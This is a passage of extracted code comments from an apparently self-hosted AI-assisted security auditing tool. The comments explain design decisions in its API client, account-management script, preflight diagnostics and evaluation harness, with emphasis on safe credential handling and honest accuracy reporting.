 * cookies otherwise, which is a surprisingly common way to spend an hour
 * wondering why a perfectly good session appears to be ignored.
 *
 * Same-origin rather than "include": the API is served from this same origin,
 * and "include" would also send credentials cross-origin - a wider grant than
 * anything here needs.
 */
```

**Line 19** 

```
/**
 * An error that carries the HTTP status and, for a 429, how long the server
 * asked us to wait. The batch runner uses this to tell a retryable rate limit
 * (pause and continue) from a fatal refusal (a budget stop), instead of pattern
 * matching on the message text.
 */
```

**Line 36** 

```
/** What a completed audit actually cost, from the provider's token counts. */
```

**Line 44** 

```
/**
 * The challenge header, when there is one.
 *
 * A token is single use and short lived (3.16), so callers obtain a fresh one
 * per request rather than holding onto it. Operators are never challenged, so
 * this is normally absent even on a server with a CAPTCHA configured.
 */
```

**Line 70** 

```
// Retry-After is in seconds; keep it so a batch can wait exactly that long.
```

**Line 76** 

```
// Real spend comes back in headers so a batch can track what it has used
```

**Line 77** 

```
// instead of accumulating estimates, which drift over many files.
```

## src/types.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/** Who produced a finding. See migration 180 for why this is recorded. */
```

**Line 4** 

```
/**
 * How much the finding can be relied on.
 *
 *   certain   mechanically verifiable - a known key prefix, a lockfile
 *             version inside a published affected range. No judgement.
 *   probable  a considered opinion that could be wrong.
 *
 * Everything the model produces is probable, however confident it sounded.
 */
```

**Line 23** 

```
/** 1-based, inclusive. Absent when the detector cannot place it. */
```

**Line 27** 

```
/**
   * MITRE CWE identifier, "CWE-89" form.
   *
   * The public catalogue, so a finding can be cross-referenced against
   * another tool or a labelled corpus instead of only against itself. The
   * previous instruction forbade naming any taxonomy and asked for opaque
   * section numbers, which made findings uncheckable and made measuring
   * accuracy impossible.
   */
```

**Line 38** 

```
/**
   * On CISA's Known Exploited Vulnerabilities catalogue (3.11).
   *
   * NOT A SEVERITY. Severity says how bad this would be; this says somebody
   * is doing it. Most published CVEs are never exploited, so a moderate one
   * that IS deserves attention ahead of a worse one that is not, and no
   * arrangement of CVSS metrics can express that - it is a fact about the
   * world this week rather than about the vulnerability.
   *
   * Carried on the finding rather than looked up during ranking because the
   * ranking also runs in the browser (L.5), which has no catalogue.
   */
```

**Line 52** 

```
/** Defaults to "model" / "probable" when a producer does not say. */
```

**Line 87** 

```
/** Groups entries audited as part of the same upload session. */
```

**Line 89** 

```
/** Which file this entry covers, when it came from a folder upload. */
```

**Line 93** 

```
/**
 * One file from an upload, kept separate rather than concatenated so it can be
 * browsed and audited on its own. Concatenating a folder produced a payload too
 * large to audit and impossible to navigate.
 */
```

**Line 103** 

```
/** Findings for this file once audited, so results survive switching files. */
```

## src/utils/exportUtils.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  REPORT EXPORT - turn a finished audit into a downloadable Markdown file
 * ===========================================================================
 *
 *  A NOTE ON NAMING, BECAUSE IT WAS WRONG HERE
 *    This file used to write "CompTIA Sentinel" and "No violations of
 *    Security+ or Cloud+ standards detected" into every exported report -
 *    while src/constants.ts explicitly instructs the model to NEVER name
 *    CompTIA, OWASP, Security+, Cloud+, CIS or NIST, and to keep category
 *    labels opaque.
 *
 *    So the product contradicted its own prompt in the one artefact a client
 *    actually keeps. Worth remembering: a rule enforced in one place and
 *    ignored in another is not a rule. If you add branding or framework names,
 *    check constants.ts first.
 *
 *  WHY THE DOWNLOAD WORKS THE WAY IT DOES
 *    A Blob is a file-shaped object in memory. Creating a temporary link,
 *    clicking it programmatically, then revoking the object URL is the
 *    standard way to trigger a download with no server involved - and
 *    revoking matters, or the blob is retained until the tab closes.
 */
```

## scripts/analyst.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run analyst - create and manage accounts
 * ===========================================================================
 *
 *  USAGE
 *    npm run analyst -- --list
 *    npm run analyst -- --create you@example.com --duty operator
 *    npm run analyst -- --password you@example.com
 *    npm run analyst -- --revoke-sessions you@example.com
 *
 *  WHY ACCOUNT CREATION IS A SHELL COMMAND AND NOT AN ENDPOINT
 *    An endpoint that creates accounts has to be protected by something, and
 *    whatever that something is becomes the real key to the system - so the
 *    endpoint has not removed the problem, only moved it somewhere less
 *    visible.
 *
 *    Requiring shell access means whoever creates an account already has the
 *    machine. There is nothing left to escalate to.
 *
 *    This is also the direct answer to the flaw that started this project:
 *    open signup plus "any valid session is an operator" was a remote code
 *    execution path reachable by clicking "sign up". No signup, no path.
 *
 *  THE PASSWORD IS TYPED, NEVER PASSED AS AN ARGUMENT
 *    Command-line arguments appear in `ps` output and in shell history. A
 *    password given as a flag is a password written to a file on disk that
 *    nobody remembers to clear.
 */
```

**Line 51** 

```
/**
 * Read a password without echoing it.
 *
 * The muted stream is why: a password typed into a terminal that echoes is a
 * password visible to anyone behind you, and left in the scrollback.
 */
```

**Line 57** 

```
/**
 * Lines already read from a non-terminal stdin.
 *
 * WHY THEY ARE BUFFERED ONCE RATHER THAN READ TWICE
 *   The first version opened a fresh readline for each prompt. The first one
 *   consumed the WHOLE piped buffer - both lines - so the second never fired
 *   its "line" event, its promise never resolved, and the process exited
 *   silently with status 0. No account, no error, nothing on screen.
 *
 *   A hang that exits cleanly is worse than a crash, because there is nothing
 *   to search for.
 */
```

**Line 82** 

```
// WHEN STDIN IS NOT A TERMINAL, DO NOT PRETEND IT IS.
```

**Line 83** 

```
//
```

**Line 84** 

```
// readline with terminal: true waits for control sequences a pipe never
```

**Line 85** 

```
// sends. A pipe is a legitimate way to run this - setup scripts, a fresh
```

**Line 86** 

```
// VPS, a test - and it simply cannot hide what it echoes, which does not
```

**Line 87** 

```
// matter when the input was never a keyboard.
```

**Line 161** 

```
// Deliberately not an update. Silently resetting an existing account's
```

**Line 162** 

```
// password because a command was re-run would be a bad surprise.
```

**Line 194** 

```
// Every existing session dies. A password change usually means "I think
```

**Line 195** 

```
// someone else has my old one", and leaving their sessions alive would
```

**Line 196** 

```
// make the change pointless.
```

## scripts/doctor.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * Preflight check: `npm run doctor`
 *
 * Answers "why isn't this working" without reading server logs. Checks the
 * environment the server will actually see, then makes two real provider
 * calls:
 *
 *   1. a trivial forced function call, which proves the key, the region, and
 *      the endpoint; and
 *   2. the actual audit request - the real system prompt, the real nested
 *      response schema, the real AUDIT_MAX_TOKENS, against the model the
 *      ladder would pick.
 *
 * The second call exists because the first one passing proves less than it
 * looks like it does. A provider can accept a two-property ping schema and
 * reject a nested one, or moderate a security-auditing prompt it would never
 * see in a ping. Every audit then fails while the preflight stays green.
 *
 * Never prints a secret: keys are shown masked, only to confirm which one is
 * loaded.
 */
```

**Line 31** 

```
// FROM THE CONFIG LAYER, NOT FROM process.env.
```

**Line 32** 

```
//   This script used to resolve every setting itself, with ?? defaults. That
```

**Line 33** 

```
//   is the bug envStr (1.1) exists to prevent: a blank line in .env is an
```

**Line 34** 

```
//   empty STRING, which is defined, so ?? keeps it. Every blank the user had
```

**Line 35** 

```
//   left at its documented default arrived here as "".
```

**Line 36** 

```
//
```

**Line 37** 

```
//   The damage was not a wrong label. baseURL became "", so the OpenAI SDK
```

**Line 38** 

```
//   fell back to api.openai.com and the DashScope key was rejected by
```

**Line 39** 

```
//   OpenAI - and doctor then blamed the user's region. A diagnostic that
```

**Line 40** 

```
//   misdiagnoses is worse than one that says nothing, because it is believed.
```

**Line 56** 

```
/** Enough of a key to identify it, never enough to use it. */
```

**Line 62** 

```
/**
 * WHAT KIND OF THING FIXES THIS.
 *
 *   The footer used to end every run with "Fix in .env", which is true of
 *   about half of what this script checks and actively misleading about the
 *   rest. Somebody whose real problem was an unrun migration, a missing nmap,
 *   or a variable exported in their shell got sent to edit a file where the
 *   answer was never going to be - and the one place they were told to look
 *   was the one place that looked correct.
 *
 *   So each failure now says what SORT of fix it needs, and the footer names
 *   only the sorts that actually came up.
 */
```

**Line 86** 

```
// ---------------------------------------------------------------
```

**Line 87** 

```
// THE MACHINE ITSELF, checked before anything that depends on it.
```

**Line 88** 

```
//
```

**Line 89** 

```
//   On a fresh install the first failures are not configuration, they are
```

**Line 90** 

```
//   absence: Node too old for the syntax this code uses, no psql to create a
```

**Line 91** 

```
//   database with, no nmap when scanning is switched on. Each produces an
```

**Line 92** 

```
//   error somewhere far from its cause - a syntax error deep in a dependency,
```

**Line 93** 

```
//   a connection refused, an ENOENT from a route.
```

**Line 94** 

```
//
```

**Line 95** 

```
//   Checking here means the answer is "install this" rather than a stack
```

**Line 96** 

```
//   trace to interpret.
```

**Line 112** 

```
// ---------------------------------------------------------------
```

**Line 113** 

```
// DOES argon2 ACTUALLY LOAD UNDER THE NODE THAT IS RUNNING NOW?
```

**Line 114** 

```
//
```

**Line 115** 

```
//   argon2 is a native addon. npm install compiles or downloads a binary for
```

**Line 116** 

```
//   the Node ABI present AT THAT MOMENT, and nothing rechecks it afterwards.
```

**Line 117** 

```
//   Switch Node major versions later - nvm makes that a one-word action - and
```

**Line 118** 

```
//   the binary no longer matches the runtime that is loading it.
```

**Line 119** 

```
//
```

**Line 120** 

```
//   THE FAILURE MODE IS THE REASON THIS CHECK EXISTS. It is not an exception.
```

**Line 121** 

```
//   The process takes SIGSEGV and dies with exit 139 and no output at all, so:
```

**Line 122** 

```
//
```

**Line 123** 

```
//     npm run analyst -- --create you@example.com --duty operator
```

**Line 124** 

```
//
```

**Line 125** 

```
//   prompts for a password, accepts it, and returns to the shell having
```

**Line 126** 

```
//   printed nothing and created nothing. Every visible signal says the machine
```

**Line 127** 

```
//   is fine. This cost real time to diagnose by hand.
```

**Line 128** 

```
//
```

**Line 129** 

```
//   IN A CHILD PROCESS, and that is not incidental: a segfault cannot be
```

**Line 130** 

```
//   caught. Probing argon2 in this process would kill doctor with the same
```

**Line 131** 

```
//   silence it exists to explain. The child dies, doctor reads the signal.
```

**Line 170** 

```
// A timeout, or something else entirely. Say what happened rather than
```

**Line 171** 

```
// guessing at a remedy for it.
```

**Line 176** 

```
/** Is a binary on PATH? execFileSync so no shell is involved, per 3.6. */
```

**Line 194** 

```
// Only worth mentioning when the feature that needs them is on. A warning
```

**Line 195** 

```
// about a missing nmap on a machine that will never scan is noise, and a
```

**Line 196** 

```
// warning nobody needs is a warning nobody reads.
```

**Line 209** 

```
// The host self-audit (7.13) degrades instead of failing: a missing probe
```

**Line 210** 

```
// binary becomes a reported GAP, not a 503, so these are warnings, not
```

**Line 211** 

```
// blockers. The point is to tell the operator WHICH parts of the audit will
```

**Line 212** 

```
// be blind before they run it, rather than after they read a thin report.
```

**Line 229** 

```
// ---------------------------------------------------------------
```

**Line 237** 

```
// SUPABASE IS GONE, AND THIS USED TO INSIST ON IT.
```

**Line 238** 

```
//   Phase 2 replaced it with argon2id and a sessions table this project owns.
```

**Line 239** 

```
//   The check stayed, reporting "missing - the server will not start" about
```

**Line 240** 

```
//   two variables the server has not read since. The server starts fine
```

**Line 241** 

```
//   without them.
```

**Line 242** 

```
//
```

**Line 243** 

```
//   That is worse than a cosmetic lie. A diagnostic exists to be believed, so
```

**Line 244** 

```
//   a false blocker sends somebody to provision an account they do not need,
```

**Line 245** 

```
//   and teaches them that this tool's failures can be ignored - which is
```

**Line 246** 

```
//   exactly when it reports a real one. Same lesson as the startup banner
```

**Line 247** 

```
//   that still named Supabase in 8.2.
```

**Line 273** 

```
// THE CHALLENGE, AND THE ONE WAY IT CAN BE HALF-CONFIGURED.
```

**Line 274** 

```
//   A secret with no site key means the widget cannot render, so nobody can
```

**Line 275** 

```
//   obtain a token and every guarded request is refused - a locked door with
```

**Line 276** 

```
//   no handle. It is silent from the outside, which is exactly the sort of
```

**Line 277** 

```
//   thing a preflight exists to say out loud.
```

**Line 302** 

```
// ---------------------------------------------------------------
```

**Line 303** 

```
// CAN ANYBODY ACTUALLY LOG IN?
```

**Line 304** 

```
//
```

**Line 305** 

```
//   doctor checked the provider thoroughly and said NOTHING about the
```

**Line 306** 

```
//   database, so "why can't I log in on my site" was unanswerable by the
```

**Line 307** 

```
//   tool built to answer exactly that. The server returns:
```

**Line 308** 

```
//
```

**Line 309** 

```
//     Authentication requires a database. DATABASE_URL is not set.
```

**Line 310** 

```
//
```

**Line 311** 

```
//   and that message is the whole truth, but it only appears at the moment
```

**Line 312** 

```
//   somebody tries to log in - which on a deployed site is after the demo.
```

**Line 313** 

```
//
```

**Line 314** 

```
//   Logging in needs FOUR things true at once, and any one of them missing
```

**Line 315** 

```
//   produces a site that looks completely healthy. Three of the four were
```

**Line 316** 

```
//   invisible until now, so a preflight that skipped them was answering the
```

**Line 317** 

```
//   easy half of the question.
```

**Line 321** 

```
// A warning and not a failure: auditing works fine without a database, and
```

**Line 322** 

```
// the evaluation harness runs with none at all. It is only login,
```

**Line 323** 

```
// persistence and the budget ledger that need it.
```

**Line 336** 

```
// A '/' IN THE PASSWORD SILENTLY TRUNCATES THE DSN.
```

**Line 337** 

```
//   postgres://user:pa/ss@host/db parses with the host wrong and no error
```

**Line 338** 

```
//   worth reading. This is why the docs say `openssl rand -hex 32` and
```

**Line 339** 

```
//   specifically not -base64, which emits '/' about half the time.
```

**Line 348** 

```
// ---------------------------------------------------------------
```

**Line 349** 

```
// WHERE THIS WILL LISTEN, which decides whether a second machine can reach
```

**Line 350** 

```
// it and whether anybody else on the network can too.
```

**Line 362** 

```
// A warning rather than a failure. It is the correct setting inside a
```

**Line 363** 

```
// container, and the wrong one on a laptop joined to a network somebody
```

**Line 364** 

```
// else runs - doctor cannot tell which this is, so it says what it means
```

**Line 365** 

```
// and lets the operator decide.
```

**Line 378** 

```
// ---------------------------------------------------------------
```

**Line 379** 

```
// VULNERABILITY DATA. Both of these are optional and both are silent when
```

**Line 380** 

```
// absent, which is exactly why they belong in a preflight: a signal that is
```

**Line 381** 

```
// off looks identical to a signal that found nothing.
```

**Line 399** 

```
// CISA adds entries most weeks, so a stale snapshot reports a
```

**Line 400** 

```
// vulnerability being exploited today as though nobody had used it.
```

**Line 406** 

```
// Never let a diagnostic's own enrichment check fail the diagnostic.
```

**Line 409** 

```
// ---------------------------------------------------------------
```

**Line 410** 

```
// Model overrides, and WHERE each value came from.
```

**Line 411** 

```
//
```

**Line 412** 

```
// "I changed .env and nothing happened" has three causes, and two of them are
```

**Line 413** 

```
// invisible without this block:
```

**Line 414** 

```
//
```

**Line 415** 

```
//   1. the edit went into .env.example, which is never read;
```

**Line 416** 

```
//   2. the variable is exported in the SHELL, and dotenv does not override an
```

**Line 417** 

```
//      existing process.env value - so the shell silently wins forever;
```

**Line 418** 

```
//   3. a stale server process is still running with its own older copy.
```

**Line 419** 

```
//
```

**Line 420** 

```
// Printing the resolved value next to its source turns all three from a
```

**Line 421** 

```
// mystery into a line of output.
```

**Line 424** 

```
/** Values as written in .env, so shell overrides can be spotted. */
```

**Line 425** 

```
/**
 * A key set twice in .env, with the LAST one winning.
 *
 * WHY THIS IS WORTH ITS OWN CHECK.
 *   dotenv parses top to bottom into an object, so a later assignment
 *   silently replaces an earlier one. Nothing warns. That turns an ordinary
 *   editing mistake - pasting a setting into a new section while the
 *   original is still further down - into a configuration that is quietly
 *   not what anybody wrote.
 *
 *   Seen for real: AUDIT_MODEL and PUBLIC_MODEL were both set to DeepSeek
 *   models, and PUBLIC_MODEL= appeared blank again in a later section. The
 *   blank won, PUBLIC_MODEL fell back to the AI_PROVIDER default, and the
 *   demo served a different vendor from the audits with nothing anywhere
 *   saying so.
 *
 *   The blank case is the nastiest, because the value that wins is not even
 *   visible in the file - it comes from a default in the code.
 */
```

**Line 488** 

```
// dotenv never overwrites a variable the shell already set, so a mismatch
```

**Line 489** 

```
// means the shell is winning and editing .env will change nothing.
```

**Line 494** 

```
// NOT an .env fix, and this was the case that made the old footer
```

**Line 495** 

```
// actively harmful: the file already says the right thing.
```

**Line 512** 

```
// ---------------------------------------------------------------
```

**Line 513** 

```
// The "Provider" heading is printed by main(), not here. This block runs at
```

**Line 514** 

```
// import time while the provider calls are async, so a heading at this point
```

**Line 515** 

```
// appeared before the database section that main() prints, and every provider
```

**Line 516** 

```
// result landed under the wrong one.
```

**Line 529** 

```
// A trivial ping proves the key, the region, and the endpoint. It does not
```

**Line 530** 

```
// prove the audit works: the real call carries a 5 KB system prompt, a nested
```

**Line 531** 

```
// response schema, and a much larger output ceiling, and a provider can accept
```

**Line 532** 

```
// the first and reject the second. That gap is exactly what made an audit
```

**Line 533** 

```
// failure hard to diagnose, so the real request shape is tested too.
```

**Line 545** 

```
// Every value below is what the SERVER will use, because it comes from the
```

**Line 546** 

```
// same functions the server calls. Doctor's whole promise is that it tests
```

**Line 547** 

```
// the real configuration, and it can only keep that by refusing to have an
```

**Line 548** 

```
// opinion of its own about what a setting means.
```

**Line 558** 

```
// Every tier gets tested, not just the first. The ladder picks by payload
```

**Line 559** 

```
// size, so a repo of small files can pass for weeks on the cheap tier and
```

**Line 560** 

```
// then fail the first time someone audits a 20 KB file on the expensive one
```

**Line 561** 

```
// - a tier that had never once been exercised.
```

**Line 562** 

```
//
```

**Line 563** 

```
// An empty ladder is not an error: selectModel() falls back to
```

**Line 564** 

```
// OPERATOR_MODEL for it (6.1), so that is what gets tested.
```

**Line 583** 

```
// 1. Reachability - ASKED THE WAY THE SERVER WOULD ASK.
```

**Line 584** 

```
//
```

**Line 585** 

```
//   This used to force a tool call unconditionally, and then reported a
```

**Line 586** 

```
//   hard failure for DeepSeek with the advice "try a different model".
```

**Line 587** 

```
//   That was wrong twice over: the server did not force a tool call for
```

**Line 588** 

```
//   these models, so the thing doctor tested was not the thing that runs;
```

**Line 589** 

```
//   and the audit worked perfectly well through JSON mode, so the model
```

**Line 590** 

```
//   needed no changing.
```

**Line 591** 

```
//
```

**Line 592** 

```
//   A diagnostic that tests a path the product does not take will
```

**Line 593** 

```
//   eventually condemn a working configuration. That is worse than no
```

**Line 594** 

```
//   check, because somebody acts on it.
```

**Line 595** 

```
//
```

**Line 596** 

```
//   THE SAME RULE APPLIES TO enable_thinking, and it is why the parameter
```

**Line 597** 

```
//   is spread in below rather than left out. The server now sends it to
```

**Line 598** 

```
//   deepseek so it can force a tool call; doctor omitting it would
```

**Line 599** 

```
//   reproduce the original 400 and report a broken configuration that
```

**Line 600** 

```
//   works. Whatever runAudit sends, this has to send.
```

**Line 647** 

```
// 2. The real audit request, once per ladder tier.
```

**Line 650** 

```
// A tier the server would not force a tool call on is not tested with
```

**Line 651** 

```
// one either. Doing so produced a warning on every run for a
```

**Line 652** 

```
// configuration that works, and a warning that is always there is a
```

**Line 653** 

```
// warning nobody reads.
```

**Line 784** 

```
/** Turns a provider error into the specific thing to go change. */
```

**Line 800** 

```
// Distinguish the two very different reasons a model 404s. Telling someone
```

**Line 801** 

```
// to add a "-us" suffix when they have actually pointed a Claude model at
```

**Line 802** 

```
// a Qwen endpoint sends them the wrong way entirely - which is exactly
```

**Line 803** 

```
// what this used to do.
```

**Line 847** 

```
/**
 * The login path, end to end, against the real database.
 *
 *  WHY THE ENV CHECK ABOVE IS NOT ENOUGH
 *    DATABASE_URL being present proves nothing. The three ways a login fails
 *    on a correctly configured URL are all silent, and all of them look
 *    identical from the browser - the site loads, the form submits, and the
 *    credentials are refused:
 *
 *      migrations never ran      no analyst table to query
 *      no account exists         "Email or password is incorrect", correctly
 *                                and unhelpfully, since login must not reveal
 *                                which accounts exist (5.4)
 *      account not allowlisted   authenticates, then gets denied everywhere
 *
 *    The last one is the cruellest, because the password WAS right. doctor is
 *    allowed to say all three plainly: it runs on the machine, for the person
 *    who owns it, so there is nobody to leak account existence to.
 */
```

**Line 885** 

```
// query() returns the rows themselves, not a pg result object.
```

**Line 886** 

```
//
```

**Line 887** 

```
// email_address, NOT email. The column names are the domain vocabulary
```

**Line 888** 

```
// chosen in phase 0, and guessing at them produced "column 'email' does
```

**Line 889** 

```
// not exist" - a check that reported a broken database on a perfectly
```

**Line 890** 

```
// good one. Copied from the login query in 07-routes/auth.ts so the two
```

**Line 891** 

```
// cannot drift.
```

**Line 904** 

```
// AUTHENTICATED IS NOT AUTHORISED, and this is the gap that produces a
```

**Line 905** 

```
// correct password followed by a refusal on every page.
```

**Line 921** 

```
// 42P01 is undefined_table. Any other error here is a real surprise and
```

**Line 922** 

```
// its own message is more useful than a guess.
```

**Line 953** 

```
// A provider call fails on a key, a region, a model name or a base URL,
```

**Line 954** 

```
// and all four of those live in .env.
```

**Line 968** 

```
// THE FOOTER NAMES ONLY THE KINDS OF FIX THAT CAME UP.
```

**Line 969** 

```
//
```

**Line 970** 

```
//   It used to say "Fix in .env" after every failing run, whatever failed.
```

**Line 971** 

```
//   Told that after an unrun migration or a Node version mismatch, somebody
```

**Line 972** 

```
//   reads a file that is entirely correct and concludes the tool is wrong -
```

**Line 973** 

```
//   and the remedy was printed directly under the failure the whole time.
```

## scripts/evaluate.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  npm run evaluate - measure what Sentinel actually catches
 * ===========================================================================
 *
 *  USAGE
 *    npm run evaluate              score the deterministic detectors only
 *    npm run evaluate -- --model   also run the language model (costs money)
 *    npm run evaluate -- --verbose list every miss and every false positive
 *    npm run evaluate -- --model --no-rules   the same, with the rule pack off
 *    npm run evaluate -- --model --yes        skip the cost confirmation
 *    npm run evaluate -- --model --concurrency 8   more audits in flight
 *    npm run evaluate -- --model --dump data.jsonl  keep the labelled rows
 *
 *  WHY THE DEFAULT EXCLUDES THE MODEL
 *    Three reasons, and they are all about what a number is worth.
 *
 *      DETERMINISTIC   the scanner returns the same answer every run, so its
 *                      score is a fact about the code rather than a sample.
 *                      The model's score moves between runs, so a single
 *                      figure from it is an estimate that should say so.
 *      FREE            no key, no budget hold, no provider outage. It runs
 *                      in CI on every pull request, which is the only way a
 *                      score stays honest - a benchmark run once at the end
 *                      measures the day it was run and nothing after.
 *      ATTRIBUTABLE    when the number moves, the cause is a change in this
 *                      repository. With the model in the mix, a drop could
 *                      equally be the vendor changing something.
 *
 *    --model is there because the model's contribution matters and should be
 *    measured too. It just should not be measured by accident, or reported
 *    without saying it was one sample.
 *
 *  WHAT AN HONEST NUMBER LOOKS LIKE
 *    Precision and recall on a 25-file corpus are indicative, not
 *    authoritative. The corpus was written by the same person who wrote the
 *    detectors, which is the standard weakness of a self-made benchmark and
 *    is worth saying out loud rather than hoping nobody asks. What it is
 *    genuinely good for is REGRESSION: whatever today's number is, tomorrow's
 *    should not be worse, and CI enforces that.
 */
```

**Line 56** 

```
// THE A AND B SWITCH FOR THE RULE PACK (6.9).
```

**Line 57** 

```
//   The pack is meant to raise precision by telling the model when something
```

**Line 58** 

```
//   is NOT a finding. That is a claim, and a claim about accuracy that is
```

**Line 59** 

```
//   never measured is a claim nobody can defend. Run the corpus twice:
```

**Line 60** 

```
//
```

**Line 61** 

```
//     npm run evaluate -- --model               with the pack
```

**Line 62** 

```
//     npm run evaluate -- --model --no-rules    without it
```

**Line 63** 

```
//
```

**Line 64** 

```
//   and compare. If precision does not move, the pack is costing tokens for
```

**Line 65** 

```
//   nothing and should be cut rather than kept out of sentiment.
```

**Line 70** 

```
/**
 * How many audits are in flight at once.
 *
 * WHY THIS IS NOT 1, AND WHY IT IS NOT 20.
 *   The loop used to be strictly sequential: ask, wait, ask. A 100-file run
 *   against a real provider is then 100 round-trips end to end, which took
 *   the better part of a quarter of an hour while the machine sat idle. The
 *   time was not compute, it was latency.
 *
 *   Billing is per TOKEN, not per second, so running several at once costs
 *   exactly the same and finishes several times sooner.
 *
 *   The ceiling is rate limits. Providers meter requests per minute, and a
 *   429 storm mid-run is a worse outcome than waiting - it turns a slow run
 *   into a failed one. Four is deliberately modest: a clear improvement that
 *   is unlikely to trip anybody's limit. Raise it with --concurrency if your
 *   account allows, and drop it to 1 to get the old behaviour back.
 */
```

**Line 96** 

```
/**
 * Where to write the labelled findings, if anywhere.
 *
 * WHY THIS IS WORTH A FLAG.
 *   A --model run already decides, for every single finding, whether it was
 *   real. That judgement is the expensive part - it is what the money buys -
 *   and until now it was reduced to four counters and thrown away.
 *
 *   So the run reported "53 true, 68 false" and discarded the 121 rows that
 *   statement was made of, which are exactly the labelled examples a
 *   per-finding model needs (L.7). Writing them out costs nothing and makes
 *   the next run's dataset a by-product of a run you were doing anyway.
 *
 *   Off by default: a script that silently writes files is a script that
 *   surprises somebody.
 */
```

**Line 118** 

```
/**
 * WHY THIS RUN IS NOT COVERED BY THE MONTHLY CEILING.
 *
 *   The evaluation calls runAudit directly, and runAudit does not take a
 *   budget hold - that is the caller's job. The audit route and the queue
 *   worker do it; this script does not, and deliberately so: an evaluation
 *   refused halfway through because the ceiling ran out would produce a
 *   PARTIAL score, and a partial score reported as a whole one is worse than
 *   no score. Precision measured over the first nine files it happened to
 *   reach is not precision.
 *
 *   The same reasoning does NOT apply to the webhook, which used to skip the
 *   budget too and where it was a genuine defect: nobody chooses to trigger a
 *   webhook, whereas somebody types this command.
 *
 *   So instead of a hold, this shows the estimated cost and asks. The
 *   protection is informed consent rather than a cap, because the failure
 *   mode being guarded against here is a surprise bill, not an unbounded one.
 */
```

**Line 159** 

```
// A ceiling that would be embarrassing to hit by accident. Below it the
```

**Line 160** 

```
// question is noise; above it, a typo in AUDIT_MODEL could be expensive.
```

**Line 163** 

```
// NO TTY MEANS NOBODY IS THERE TO ANSWER.
```

**Line 164** 

```
//   Prompting anyway waits for input that will never arrive, so the script
```

**Line 165** 

```
//   hangs rather than failing - which in CI is worse than refusing,
```

**Line 166** 

```
//   because a hung job holds a runner until somebody notices. Caught by
```

**Line 167** 

```
//   running it with stdin closed.
```

**Line 188** 

```
/** Detect everything that needs no provider. */
```

**Line 198** 

```
// The source label is passed so the rule pack selects by language, exactly
```

**Line 199** 

```
// as it would in a real audit. Evaluating a configuration the product never
```

**Line 200** 

```
// runs would measure the wrong thing.
```

**Line 214** 

```
// Only score a case against detectors that are actually running. Judging
```

**Line 215** 

```
// the secret scanner against a SQL injection label would count a miss it
```

**Line 216** 

```
// was never asked to make, and report a recall number that says more about
```

**Line 217** 

```
// which detectors ran than about how good any of them is.
```

**Line 242** 

```
// Resolved once, and only used to give classifyAuditError enough context
```

**Line 243** 

```
// for its provider-specific hints.
```

**Line 247** 

```
// Per-case findings plus which were real, for the corroboration-lift measure
```

**Line 248** 

```
// (Phase 11 Step 2). Collected here because the worker is the only place that
```

**Line 249** 

```
// still holds both the findings and the judgement that labels them.
```

**Line 261** 

```
/**
   * ONE BAD RESPONSE MUST NOT DESTROY THE RUN.
   *
   *   It used to. A run against qwen-plus died on the sixth file of
   *   twenty-five with "Model returned a malformed report": no score, no
   *   partial result, and the five already audited had been paid for and
   *   thrown away. That is the worst possible shape of failure in a script
   *   whose whole job is spending money to produce a number.
   *
   *   So a failing case is RECORDED AND SKIPPED, and the summary says how
   *   many were lost.
   *
   * AND FIFTY-ONE FAILURES IN A ROW MUST NOT BE PATIENTLY RETRIED.
   *
   *   A later run exhausted its free quota halfway through and made 51 more
   *   doomed calls, each a network round-trip, before reporting a score that
   *   was unusable anyway. Skipping a bad file is right; continuing to
   *   hammer a provider that has said "no" fifty times is not.
   *
   *   FATAL kinds are the ones asking again cannot fix: a rejected key, an
   *   exhausted quota, a model that does not exist. After ABORT_AFTER of
   *   them with no success in between, the run stops and says why.
   *
   *   The streak resets on ANY success, so a provider that is merely flaky
   *   never trips it - only one that is consistently refusing.
   */
```

**Line 319** 

```
// PRINTED IN CORPUS ORDER EVEN THOUGH THEY FINISH OUT OF ORDER.
```

**Line 320** 

```
//   With several audits in flight, completions arrive in whatever order
```

**Line 321** 

```
//   the provider answers. Printing them as they land would make two runs
```

**Line 322** 

```
//   of the same corpus produce differently ordered output, which is
```

**Line 323** 

```
//   miserable to diff and makes a scrolling log hard to follow.
```

**Line 324** 

```
//
```

**Line 325** 

```
//   So results are held by index and the contiguous prefix is flushed
```

**Line 326** 

```
//   whenever it grows. Output stays deterministic and still appears while
```

**Line 327** 

```
//   the run is going.
```

**Line 358** 

```
// FEATURES ARE EXTRACTED HERE, NOT IN THE TRAINING SCRIPT.
```

**Line 359** 

```
//   Training happens in Python and scoring happens in TypeScript, so
```

**Line 360** 

```
//   computing the features twice would invite training/serving skew -
```

**Line 361** 

```
//   a mismatch that produces no error and quietly wrong predictions.
```

**Line 362** 

```
//   One definition, exported.
```

**Line 406** 

```
// Everything never attempted is recorded too, so the denominator below
```

**Line 407** 

```
// cannot quietly include files nobody measured.
```

**Line 418** 

```
// JSONL with a header line naming the feature order. The Python side
```

**Line 419** 

```
// must never assume the order; if a feature is added here and the header
```

**Line 420** 

```
// is ignored, the model learns from columns that shifted under it.
```

**Line 434** 

```
// Summarise over what actually ran, not over what was asked for, or every
```

**Line 435** 

```
// rate is silently divided by a denominator that includes files nobody
```

**Line 436** 

```
// measured.
```

**Line 442** 

```
// A SCORE OVER 24 OF 25 FILES IS NOT A SCORE OVER 25.
```

**Line 443** 

```
//   Said before the numbers rather than after them, because a reader who
```

**Line 444** 

```
//   sees "precision 96%" and only afterwards learns a file was dropped has
```

**Line 445** 

```
//   already formed the wrong impression. The whole argument of this script
```

**Line 446** 

```
//   is that a partial result presented as a whole one is worse than none.
```

**Line 466** 

```
// THE POINT ESTIMATES ABOVE ARE ONE SAMPLE, AND A SMALL ONE.
```

**Line 467** 

```
//   Reporting "100%" from seven observations as though it were a property
```

**Line 468** 

```
//   of the detector is the same overclaim this project criticises a model
```

**Line 469** 

```
//   for: a confident number without evidence proportional to the
```

**Line 470** 

```
//   confidence. The interval is what the evidence actually supports.
```

**Line 471** 

```
//
```

**Line 472** 

```
//   Precision is measured over everything reported (tp + fp); recall over
```

**Line 473** 

```
//   everything that was really there (tp + fn). See L.4 for why the Wilson
```

**Line 474** 

```
//   interval and not the textbook one.
```

**Line 504** 

```
/**
